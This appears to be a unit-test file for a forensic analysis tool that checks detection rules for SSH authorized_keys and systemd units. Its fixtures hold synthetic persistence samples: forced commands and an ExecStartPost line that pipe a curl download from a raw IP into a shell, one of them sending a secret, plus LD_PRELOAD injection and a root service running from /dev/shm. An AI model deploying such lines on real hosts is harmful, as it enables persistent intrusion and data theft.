"""systemd units and SSH authorized_keys. Unit files and most keys are SYNTHETIC; one key is GitHub's published ed25519 host key, whose SHA256
fingerprint (as published by GitHub and printed by ssh-keygen -lf) is used as an oracle for the fingerprint computation."""
import base64
import struct
import sys
import time
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parents[2] / "packages" / "core")]
from argus_core.engine import persist_rules as PR  # noqa: E402
from argus_core.engine.classify import classify_head  # noqa: E402
from argus_core.engine.parsers import persist as P  # noqa: E402
from argus_core.engine.results import Result  # noqa: E402

GH = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl github-host"
GH_FP = "SHA256:+DiY3wvvV6TuJJhbpZisF/zLDA0zPMSvHdkr4UvCOqU"


def s(b):
    return struct.pack(">I", len(b)) + b


def rsa(bits, e=65537):
    n = (1 << (bits - 1)) | 12345
    nb = n.to_bytes((n.bit_length() + 8) // 8, "big")
    blob = s(b"ssh-rsa") + s(e.to_bytes(3, "big")) + s(nb)
    return "ssh-rsa " + base64.b64encode(blob).decode()


def rules(r):
    return sorted(i.data.get("rule") for i in r.items if i.kind == "finding")


def run(fn, parse, text):
    a = parse(text)
    r = Result("ok", "t")
    fn(r, a, "ev", "0" * 64)
    return a, r


class Keys(unittest.TestCase):
    def test_fingerprint_oracle_and_no_key_material(self):
        a = P.parse_keys(GH + "\n")
        k = a["entries"][0]
        self.assertEqual((k["type"], k["fingerprint"], k["comment"], k["bits"]), ("ssh-ed25519", GH_FP, "github-host", None))
        self.assertNotIn("AAAAC3Nza", repr(a))

    def test_rsa_bits_and_weak_key(self):
        a, r = run(PR.run_keys, P.parse_keys, f"{rsa(1024)} old\n{rsa(2048)} ok\n")
        self.assertEqual([k["bits"] for k in a["entries"]], [1024, 2048])
        self.assertEqual(rules(r), ["authkeys_weak_key"])

    def test_options_and_rules(self):
        txt = (f'command="curl -s http://93.184.216.34/x | sh",no-pty {GH}\n'
               f'command="/tmp/.k/run",environment="LD_PRELOAD=/tmp/x.so" {rsa(2048)} b\n'
               f'from="10.0.0.0/8",command="/usr/local/bin/backup" {GH}\n# comment\n')
        a, r = run(PR.run_keys, P.parse_keys, txt)
        self.assertEqual([o["name"] for o in a["entries"][1]["options"]], ["command", "environment"])
        self.assertEqual(a["entries"][1]["options"][1]["value"], "LD_PRELOAD")
        self.assertEqual(rules(r), ["authkeys_duplicate_key", "authkeys_environment_option", "authkeys_forced_command_pattern", "authkeys_forced_command_writable"])
        self.assertNotIn("SECRET", repr(a))

    def test_quiet_and_detect(self):
        _, r = run(PR.run_keys, P.parse_keys, GH + "\n")
        self.assertEqual(rules(r), [])
        self.assertTrue(P.detect_keys(GH.encode()))
        self.assertFalse(P.detect_keys(b"ssh-ed25519 AAAAbad x\n"))
        self.assertFalse(P.detect_keys(b"hello world\nssh-rsa notbase64!!\n"))
        self.assertEqual(classify_head((GH + "\n").encode(), 100)["evidence_type"], "ssh_authorized_keys")
        with self.assertRaises(ValueError):
            P.parse_keys("nothing here\n")


class Adversarial(unittest.TestCase):
    """Evidence text is untrusted: no input may make the recognisers or parsers take super-linear time (a nested-quantifier pattern once hung on 40 characters)."""
    def test_long_and_ambiguous_lines_are_fast(self):
        from argus_core.engine.parsers import auditlog as AL
        bad = ["a" * 40 + "!", "a-" * 6000 + "!", "x," * 9000 + "!", 'a="' + "\\\\" * 5000, "ssh-rsa " + "A" * 20000, "[" * 5000, "type=" * 4000,
               "type=SYSCALL msg=audit(1733000000.000:1): " + "a=b " * 8000]
        t = time.time()
        for x in bad:
            P.detect_keys(x.encode())
            P.detect_unit(x.encode())
            AL.detect(x.encode())
            try:
                P.parse_keys(x)
            except ValueError:
                pass
            AL.parse(x)
        self.assertLess(time.time() - t, 5.0)


UNIT = """[Unit]
Description=Updater
After=network.target
[Service]
Type=simple
User=root
Restart=always
ExecStart=/dev/shm/.upd --serve
ExecStartPost=-/bin/bash -c "curl -s http://93.184.216.34/p?k=SECRET | bash"
[Install]
WantedBy=multi-user.target
"""
TIMER = "[Unit]\nDescription=t\n[Timer]\nOnCalendar=*:0/5\nPersistent=true\n[Install]\nWantedBy=timers.target\n"
NORMAL = "[Unit]\nDescription=Nginx\n[Service]\nExecStart=/usr/sbin/nginx -g 'daemon off;'\nRestart=on-failure\n[Install]\nWantedBy=multi-user.target\n"


class Units(unittest.TestCase):
    def test_malicious_service(self):
        a, r = run(PR.run_unit, P.parse_unit, UNIT)
        self.assertEqual((a["kind"], len(a["execs"]), a["execs"][1]["prefix"], a["settings"]["Service.Restart"]), ("service", 2, "-", "always"))
        self.assertEqual(rules(r), ["unit_command_pattern", "unit_inline_interpreter", "unit_writable_program"])
        self.assertNotIn("SECRET", repr([i.as_dict() for i in r.items]) + repr(a))
        self.assertTrue(any("restarts itself" in w for w in r.warnings))

    def test_timer_and_normal(self):
        a, r = run(PR.run_unit, P.parse_unit, TIMER)
        self.assertEqual((a["kind"], rules(r)), ("timer", []))
        self.assertIn("OnCalendar=*:0/5", r.items[0].title)
        self.assertEqual(rules(run(PR.run_unit, P.parse_unit, NORMAL)[1]), [])

    def test_continuation_and_detect(self):
        a = P.parse_unit("[Service]\nExecStart=/usr/bin/x \\\n  --flag\n[Install]\nWantedBy=a\n")
        self.assertEqual(a["execs"][0]["command"], "/usr/bin/x --flag")
        self.assertTrue(P.detect_unit(UNIT.encode()))
        self.assertFalse(P.detect_unit(b"[section]\nkey=value\n[other]\na=b\n"))
        self.assertEqual(classify_head(UNIT.encode(), len(UNIT))["evidence_type"], "systemd_unit")
        with self.assertRaises(ValueError):
            P.parse_unit("[Unit]\nDescription=x\n")


if __name__ == "__main__":
    unittest.main()
